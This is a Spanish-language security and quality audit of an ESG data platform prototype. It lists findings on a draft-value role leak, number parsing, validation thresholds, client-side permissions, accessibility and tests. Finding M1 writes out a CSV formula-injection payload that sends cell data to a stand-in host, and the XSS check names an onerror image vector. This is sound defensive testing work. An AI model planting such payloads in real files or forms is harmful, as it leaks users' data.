# Auditoría independiente del prototipo de la plataforma de datos ESG (Sfira)

Fecha: 16-12-2026 · Alcance: `alt/prototipo/index.html`, `alt/build/*`, `alt/test/*`, datos de catálogo · Modo solo lectura (no se ha modificado ningún archivo existente; mis scripts y capturas están en `audit/scripts/` y `audit/shots/`).

## Veredicto (cinco líneas)

1. La aritmética de los dashboards es correcta: recalculé de forma independiente (en Python, con el generador de datos ficticios portado) 3 totales, 2 proporciones, un sí/no, una media y una comparación de «mismas n», y todo coincide al dígito.
2. Hay **una fuga crítica de rol**: el panel de una iniciativa del plan de acción muestra a la gestora (y a Sfira) el **valor en borrador, sin validar y sin cierre parcial** del dato vinculado («Último valor: 3.557 tCO2e (2026 (Borrador))»).
3. La validación de entrada tiene huecos que corrompen datos: el número se interpreta siempre con convención española (en inglés, «41,250» se guarda como 41,25), una caída a 0 (−100 %) no genera aviso, y los valores con error de formato o negativos entran en el cierre parcial y llegan a dashboards y exportaciones (`NaN` en el Excel).
4. El front escapa bien el HTML (ninguno de los 7 vectores XSS probados se ejecutó), pero el CSV permite inyección de fórmulas, y todos los permisos de rol se aplican solo en la interfaz.
5. Las pruebas existentes dan una seguridad excesiva: buena parte compara la aplicación consigo misma (`__dash.rec`, `dTableData`). El control de fugas solo mira el panel de comentarios, así que no detectó la fuga crítica, y los umbrales no se prueban en los bordes.

## Tabla de hallazgos

Leyenda del estado: **C** = confirmado ejecutándolo o leyendo la línea exacta; **S** = sospecha. Ámbito: **Real** = requisito que debe trasladarse a la aplicación real; **Proto** = solo afecta al prototipo.

| id | gravedad | área | descripción | cómo reproducir | evidencia | estado | ámbito |
|---|---|---|---|---|---|---|---|
| C1 | Crítico | Fuga de rol | El panel de una iniciativa muestra a gestora y Sfira el valor 2026 **en borrador** del dato vinculado, sin validar y sin cierre parcial, y lo etiqueta «(Borrador)». | Gestora → Planes → Industrias Metálicas → «Sustitución de calderas…». Aparece «Último valor: 3.557 tCO2e (2026 (Borrador))». Si la participada escribe 777777, la gestora ve «777.777 tCO2e (2026 (Borrador))». | `plans.js:52` `dpLatest` lee `sub(c,'A26').vals` sin `gval()` ni rol. Script `audit/scripts/t_leak.py`; captura `audit/shots/leak_plan_gest.png` | C | Real |
| A1 | Alto | Datos / entrada | `parseNum` interpreta siempre la coma como decimal y el punto como miles, sea cual sea el idioma. En EN, «41,250» se guarda como 41,25; «1,234.5» como 1,2345; «0x10» como 16. Si hay dato del año anterior, salta el aviso de unidad; si no lo hay, el error pasa sin aviso. | Idioma EN → cuestionario → alcance 3 → escribir `41,250.5` | `logic.js:231-233`. Salida: `EN typed 41,250.5 -> ['41,250.5', 41.2505]` (`t_parse.py`) | C | Real |
| A2 | Alto | Validación | Una caída a 0 (−100 %) no genera ningún aviso ni exige comentario. Tampoco lo genera un valor nuevo cuando el anterior es 0 (variación infinita). | Alcance 1 de c1 (anterior 3.686) = 0. La columna «Var.» muestra −100 %, pero el mensaje está vacío y el envío no se bloquea. Agua de c4 (anterior 0) = 500: tampoco hay aviso. | `logic.js:314` `if(p!=null&&p>0&&e.v>0)` excluye v=0 y p=0. `t_thr.py`: `[0,0,null,null]`, `prev0 … warn:null` | C | Real |
| A3 | Alto | Cierre parcial / exportación | El cierre parcial copia también los valores **inválidos** (error de formato, negativos), que llegan a la gestora. Un −300 t entra en el total de residuos de 2026 (12.281,4 t). Un valor no numérico se exporta como «NaN» en la vista previa y como `<v>NaN</v>` (celda numérica no válida) en el .xlsx, mientras la celda de Datos muestra «—». | Participada: residuos `-300` y alcance 3 `12,5,3` → gestora: cierre parcial de c1 → Datos, Dashboards › Ambiental y Exportar .xlsx | `camp.js:65` (`doPC` sin filtrar), `dash.js:86` (`rec` solo descarta NaN), `ui.js:216` (`exportRows` solo descarta null). `t_neg.py`: `rec c1 2026 waste {'v': -300,'p': True}`; xlsx `E7 <v>NaN</v>` | C | Real |
| M1 | Medio | Seguridad / exportación | Inyección de fórmulas en CSV: las celdas que empiezan por `=`, `+`, `-` o `@` se exportan tal cual. Ocurre en el «Valor original» de Datos y en el título, el rol y las notas del plan. El .xlsx es seguro: se guarda como texto, 0 fórmulas. | Participada: renovable en kWh = `=HYPERLINK("http://e.example/?q="&A1,"clic")`, o iniciativa con ese título → exportar CSV como gestora | `dl.js:21` `toCSV` no neutraliza el primer carácter. Salida en `t_xss.py` | C | Real |
| M2 | Medio | Validación / texto | El aviso de posible error de unidad dice siempre «unas 1000 veces», aunque la relación sea ×150 (en la columna sí sale ×100) | Alcance 1 = 552.900 (×150) | `extra.js:4` `x:…format(1000)` fijo | C | Real |
| M3 | Medio | Dashboards | En año parcial, la comparación «mismas n en el año anterior» solo existe para sumas y ratios. Sí/no, media, recuento y distribución muestran «Parcial» sin comparación: Encuesta 2026 = 100 % con 3/6 junto a 83,3 % con 6/6; brecha 2026 = 9,7 % (3/6) frente a 11,2 % (6/6). | Gestora → Dashboards → Social | `dash.js:106` condición `d.kind==='sum'\|\|'ratio'` | C | Real |
| M4 | Medio | Reglas no implementadas | La naturaleza temporal (flujo = suma de trimestres; saldo = cierre; media) y la agregación del catálogo son **solo etiquetas**: no hay derivación anual a partir de trimestres, y T4 y Anual son campañas independientes. Cuatro derivados del catálogo no tienen fórmula implementada (`env-energy-intensity-revenue`, `env-waste-hazardous-total`, `gov-board-total`, `env-energy-production-nonrenewable-share`). | Búsqueda de `.nat`: solo aparece en textos de interfaz | `logic.js:147-157` (`FN`); grep sin uso de `nat` en el cálculo | C | Real |
| M5 | Medio | Permisos | Toda la autorización está en la interfaz: `onField` escribe sin comprobar `editable()`, las acciones del plan (`inisave`/`iniupd`/`inidel`) no comprueban el rol, y el estado de todas las participadas está en el cliente (`window.__S()`). | Consola: `__S().subs['c2|A26'].vals` como participada | `ui.js:420`, `plans.js` (acciones), `ui.js:460` | C | Real (en la aplicación real, aplicar en el servidor) |
| M6 | Medio | Cierre parcial | No existe un «borrador guardado» separado del estado vivo: cada tecla actualiza `s.vals`, así que el cierre parcial (y Sfira) capturan cambios que la participada aún no ha guardado. «Cambios sin guardar» es solo un rótulo. | Escribir un valor sin pulsar Guardar → gestora fuerza un cierre parcial → el valor aparece | `ui.js:421-422` (actualiza `e.v` en cada `input`); `camp.js:65` | C | Real |
| M7 | Medio | Comentarios / fuga potencial | El panel de la gestora promete «Solo nombres de datos, sin valores», pero los hilos son texto libre y comunes a los tres roles. Las devoluciones de Sfira citan valores por naturaleza (semilla: «El valor es unas 1.000 veces el de 2025… en kg»). | Gestora → Campaña → Comentarios (c3) | `r7.js:7` (`cNoVal`), `qv.js:127` | C (texto) / S (riesgo de que se filtren valores) | Real: decidir la política |
| M8 | Medio | Accesibilidad | Diálogos: cuando el botón primario está desactivado (envío bloqueado) el foco no entra en el diálogo, nunca queda atrapado (`aria-modal` sin trampa de foco) y al cerrar no vuelve al botón que lo abrió | Participada → Enviar → Tab ×12: el foco recorre la página de detrás | `ui.js:353`. `t_a11y.py`: `['OUT:role','OUT:role',…]` | C | Real |
| M9 | Medio | Pruebas | Comprobaciones circulares: lo «esperado» se calcula con `window.__dash.rec` (el código que se prueba), y el pptx se compara con la tabla de pantalla, que sale de la misma `dTableData`, con una tolerancia del 0,1 % (±255 t sobre 255.392). La prueba de fugas solo mira el panel de comentarios y valores ≥100, así que no detectó C1. Los umbrales se prueban al 15/25/90/150 %, no en los bordes ni con 0. Varias pruebas dependen de `__demoFillAll`. | — | `e2e.py:31,48,326,285-286`; `pptverify.py` (`abs(a-b)<=max(0.051,abs(a)*1e-3)`); `e2e.py:397` | C | Proto (traslado: pruebas con valores esperados fijados a mano) |
| B1 | Bajo | Validación | El borde inverso ×1/2500 queda fuera por coma flotante: v = p/2500 da «var» en vez de «unit» (q = 0,000399999…) | `check` con v = 1,4744 (anterior 3.686) | `logic.js:315`; `t_thr.py` | C | Real (comparar con `p/v`, no con `v/p`) |
| B2 | Bajo | Dashboards | Las líneas unen el punto del año parcial con un conector punteado (`.pconn`). La regla dice «sin unir a la tendencia». | Gestora → ESG → Intensidad | `dash.js:145`; 1 `.pconn` en `esg-int` | C | Real (decisión de diseño) |
| B3 | Bajo | Idiomas | `<html lang>` se queda en «es» en inglés; el grupo de idioma tiene `aria-label="Idioma"` fijo; los detalles del registro sembrado y de las acciones quedan en el idioma del momento («7 datos · 6 participadas», «recordatorio n.º») | EN → Sfira → Auditoría | `ui.js:90`; ausencia de `documentElement.lang` | C | Real |
| B4 | Bajo | Robustez | Cambiar de idioma con el diálogo «Reabrir» abierto borra el motivo escrito; la nota de avance del plan (`upd-note`) tampoco se guarda en el estado | Sfira → c4 → Reabrir → escribir → EN | `ui.js:335`; `reoR` no se guarda en `S` | C | Proto |
| B5 | Bajo | Coherencia | El registro sembrado no cuadra con los datos: «Campaña abierta · 24 datos» cuando hay 29 entradas (39 contando derivados); los cierres parciales dicen 17, 19 y 11 datos, pero las instantáneas tienen 27, 29 y 11 | Sfira → Auditoría | `logic.js:283,286,289` | C | Proto |
| B6 | Bajo | Exportación | Sin la capacidad `downloads` de claude.ai, los botones de copiar (que no la necesitan) se ocultan junto con las descargas. Si el filtro deja cero participadas, descargar no hace nada y no avisa. | Abrir el html fuera de claude.ai | `style.css` `.dlc{display:none!important}`; `dash.js` `dlCard` `if(!C.cos.length)return` | C | Proto |
| B7 | Bajo | Accesibilidad | Los puntos de los gráficos de línea miden 12×12 px como objetivo táctil (41 en el dashboard de la gestora) | 390 px → Dashboards | `t_a11y.py` `BUTTON.dpt 12x12: 41` | C | Real |
| B8 | Bajo | Mantenibilidad | Capas apiladas: `r7.js`/`r8.js` sobrescriben 23 claves de texto de `dash.js`, `qv.js` y `ui.js` (p. ej. `kValS` pasa a vacío). Hay unas 80 claves sin uso, 5 funciones muertas (`provTag`, `valTag`, `thChip`, `cmpBars`, `xmlEsc`), `A.sec` definida dos veces, parches por envoltura de `A.opensub`/`A.openq`, tres suites casi idénticas (`e2e.py`, `e2e_r5.py`, `e2e_r6.py`) y un intermedio `tpl.html` en `build/`. | — | `audit/scripts/dupkeys.js` | C | Proto |
| B9 | Bajo | Dependencias | Las librerías de CDN se cargan sin SRI. `xlsx@0.18.5` tiene CVE conocidos (CVE-2023-30533 y CVE-2024-22363) en la lectura de archivos; aquí solo se escribe. Los ganchos de depuración (`__T`, `__S`, `__LOG`, `__demoFillAll`, `__dash`, `__cm`) se publican en el artefacto. | — | `dl.js:10`, `ppt.js:12`, `qv.js:188`, `ui.js:460` | C (presencia) / S (impacto bajo) | Real |
| B10 | Bajo | Pruebas | Las pruebas existentes escriben y borran fuera de su carpeta: `e2e_r5.py:8` borra `prototipo/shots/*.png`, y `ppttest.py` escribe en `altshots/`. Por eso no las ejecuté (modo solo lectura). | — | `e2e_r5.py:7-8` | C | Proto |
| B11 | Bajo | Información a la gestora | La columna «Alertas abiertas» de la campaña revela que un valor no validado varía más del 20 % o es ×100 respecto al año anterior. Es una señal derivada de valores sin validar; probablemente aceptable, pero conviene decidirlo. | Gestora → Campaña Anual 2026 | `camp.js:27` (`openWarn`) | C | Real: decidir |

## Qué comprobé y resultó correcto (con cifras)

- **La página publicada corresponde a las fuentes.** Reconstruí con la misma lógica de `rebuild.sh`/`assemble.py`/`cat.py` en un directorio propio: `index.html` es idéntico byte a byte (`cmp` sin diferencias) y `head.html` está sincronizado con `style.css`.
- **Totales** (recalculados en Python sin usar el código de la aplicación, `audit/scripts/recalc.py`, y leídos de la interfaz):
  - Emisiones totales 2025, todas: **255.392 tCO2e**. Por participada: 45.676 + 40.435 + 5.712 + 2.933 + 113.075 + 47.561.
  - 2023: 266.434 · 2024: 260.828.
  - Fondo II 2025: **161.684**. Fondo I: 139.384. Con los dos fondos, la interfaz da 255.392, no 301.068: c1, que está en los dos fondos, cuenta una vez.
  - Plantilla 2024, Fondo II: **1.741** FTE.
- **Proporciones recalculadas a partir de la suma de componentes:**
  - Renovable 2023: Σ renovable / Σ total = **9,91 %**. Si fuera media de porcentajes daría 25,9 %; la interfaz usa la suma (0,09905…).
  - Mujeres en el consejo: 15,56 % / 25,58 % / 25,58 %.
  - Intensidad 2025: 437,49 tCO2e/M EUR. Rotación 2025: 14,51 %.
- **Sí/no:** encuesta periódica 50,0 % / 66,7 % / 83,3 % (3, 4 y 5 de 6).
- **Brecha salarial:** media simple, rotulada como tal: 13,7 % / 12,5 % / 11,2 %.
- **«Mismas n»:** 2026 = **8.481** (c3 provisional + c4 validada, 2 de 6) frente a **8.645** de esas mismas 2 en 2025 → −1,9 %. Rotulado «Parcial: 2 de 6».
- **Conversión de unidades** (ida y vuelta, se conservan valor y unidad originales):
  - 23.040 GJ → 6.400 MWh; 23,04 TJ → 6.400 MWh.
  - 41.250.000 kgCO2e → 41.250 t; 41,25 ktCO2e → 41.250 t.
  - 300.000 kg → 300 t.
  - 86,1 M EUR → 86.100.000 EUR; 86.100 k EUR → igual.
  - Proporciones guardadas de 0 a 1.
- **Umbrales:**
  - Exactamente +20 % y −20 % no avisan: probé 1.000 valores anteriores enteros y ninguno dio un falso aviso por coma flotante. Coincide con «> 20 %».
  - ×100 y ×2.500 incluidos; ×99,999 → «var»; ×2.500,001 → «var».
  - ×1/100 incluido.
  - Negativo → error de formato.
  - (Huecos: A2 y B1.)
- **Estados:** solo Sfira valida, devuelve y reabre. Reabrir deja el envío en Devuelto con todo editable y convierte los valores validados en provisionales para la gestora. Validar acepta lo no devuelto. En Enviado y Validado, los controles quedan desactivados. «Ninguna» en ciberseguridad excluye a las demás.
- **Aislamiento de la participada:** 22 pantallas en ES y EN (inicio, lista, histórico, plan, las 4 pestañas de dashboards con «Ver datos», filtros, comentarios y avisos) más el Excel de pestaña descargado: ningún nombre de otra participada ni de sus usuarios (`t_part.py`).
- **Gestora:** en 7 vistas, el valor en borrador marcado (777777) no aparece en ningún sitio salvo en el panel de C1.
- **XSS:** inyecté `<img src=x onerror=…>` con comillas y `&` en el texto libre, comentarios con mención, motivo de no disponible, título, responsable, descripción y nota de iniciativa, motivo de devolución, motivo de reapertura y valor original. Recorrí todas las vistas: `window.__x` = undefined, 0 `<img>` en el DOM. No hay `eval`, `new Function` ni `insertAdjacentHTML`.
- **Diseño adaptable y accesibilidad:** sin desplazamiento horizontal a 390 y a 1024 px en 19 pantallas. Todos los controles visibles tienen nombre accesible. El contraste del texto es ≥ 4,5:1 en claro y oscuro (solo fallan separadores decorativos ocultos a lectores de pantalla). La traducción al inglés está completa salvo los datos sembrados y lo señalado en B3.

## Qué no pude comprobar y por qué

- **Ejecutar las suites existentes:** escriben y borran archivos fuera de mi carpeta (B10). Me basé en `final2.log` (todas en verde) y en leer su código.
- **Abrir los .xlsx y .pptx en Excel o PowerPoint reales:** no hay Office. Sospecho que la celda `<v>NaN</v>` (A3) hará que Excel ofrezca «reparar» el archivo, pero no está verificado.
- **Pegar desde el portapapeles en Office, y la capacidad `downloads` real de claude.ai:** usé el mismo simulacro que las pruebas.
- **Fuentes de Google y librerías de CDN reales:** la red las bloquea. Las sustituí por las copias locales, como hacen las pruebas.
- **Lector de pantalla real y pruebas táctiles en dispositivo.**
